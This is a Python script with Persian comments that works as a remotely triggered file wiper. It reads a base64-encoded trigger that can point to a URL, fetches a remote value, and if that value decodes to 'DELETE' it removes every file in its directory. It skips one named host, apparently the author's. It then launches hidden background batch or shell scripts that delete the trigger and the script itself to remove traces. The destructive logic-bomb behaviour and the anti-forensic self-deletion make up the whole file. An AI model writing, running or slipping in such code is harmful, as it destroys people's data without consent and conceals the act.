import os
import base64
import subprocess
import sys
import requests
import socket
import tempfile
import time

CONFIRM_SELF = True

hostname = socket.gethostname()


os.environ.pop('http_proxy', None)
os.environ.pop('https_proxy', None)


# تنظیمات
trigger_path = "code.bin"
target_dir = "."
exclusions = {os.path.basename(trigger_path), os.path.basename(__file__)}

encoded = "ZGVsZXRl"
encoded_upper = "REVMRVRF"





def read_trigger(path):
    try:
        with open(path, "rb") as f:
            b64 = f.read().strip()
            git_path = base64.b64decode(b64).decode("utf-8").strip()

        # مرحله دوم: اگر لینک اینترنتی بود، دانلودش کن
        if git_path.startswith("http://") or git_path.startswith("https://"):
            r = requests.get(git_path, timeout=5)
            if r.status_code != 200:
                return None
            bb64 = r.text.strip()
        else:
            # اگر فایل لوکال بود
            with open(git_path, "rb") as file:
                bb64 = file.read().strip()

        return base64.b64decode(bb64).decode("utf-8").strip()

    except Exception as e:
        print("error with trigger:", e)
        return None



def gather_files(dir_path):
    files = []
    for name in os.listdir(dir_path):
        if name in exclusions:
            continue
        fp = os.path.join(dir_path, name)
        if os.path.isfile(fp):
            files.append(fp)
    return files


def main():
    trigger = read_trigger(trigger_path)
    if trigger is None:
        return

    if hostname == "DeMoN":
        return

    if trigger.upper() != "DELETE":
        return

    files = gather_files(target_dir)
    if not files:
        return

    for p in files:
        print(p)

    sent = 0
    for p in files:
        try:
            os.remove(p)
            sent += 1
        except Exception as e:
            print(f"{p}: {e}")
    print(f"\nانجام شد {sent}")
    if CONFIRM_SELF:
        try:
            schedule_self_delete(__file__, trigger_path)
        except Exception as e:
            print("خطا در برنامه‌ریزی حذف خود:", e)


def schedule_self_delete(script_path: str, trigger_path: str):
    """
    ایجاد و اجرای اسکریپت موقتی که پس از خروج برنامه
    فایل trigger و خودِ script را حذف کند و سپس خودش را حذف کند.
    سازگار با Windows و POSIX.
    """
    script_path = os.path.abspath(script_path)
    trigger_path = os.path.abspath(trigger_path)

    if os.name == 'nt':
        # Windows .bat
        bat = f"""@echo off
timeout /t 3 /nobreak >nul 2>&1
del /F /Q "{trigger_path}" >nul 2>&1
del /F /Q "{script_path}" >nul 2>&1
del /F /Q "%~f0" >nul 2>&1
"""
        fd, bat_path = tempfile.mkstemp(suffix=".bat", text=True)
        os.close(fd)
        with open(bat_path, "w", encoding="utf-8") as f:
            f.write(bat)
        # اجرای بات در پس‌زمینه (Detached)
        try:
            subprocess.Popen(["cmd", "/c", bat_path], creationflags=0x08000000)
        except Exception:
            # fallback ساده
            subprocess.Popen(["cmd", "/c", bat_path])
    else:
        # POSIX shell
        sh = f"""#!/bin/sh
sleep 2
rm -f "{trigger_path}" 2>/dev/null || true
rm -f "{script_path}" 2>/dev/null || true
rm -- "$0" 2>/dev/null || true
"""
        fd, sh_path = tempfile.mkstemp(suffix=".sh", text=True)
        os.close(fd)
        with open(sh_path, "w", encoding="utf-8") as f:
            f.write(sh)
        os.chmod(sh_path, 0o700)
        # اجرای اسکریپت در پس‌زمینه
        try:
            subprocess.Popen(["nohup", "sh", sh_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        except Exception:
            subprocess.Popen(["sh", sh_path], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)


if __name__ == "__main__":
    main()
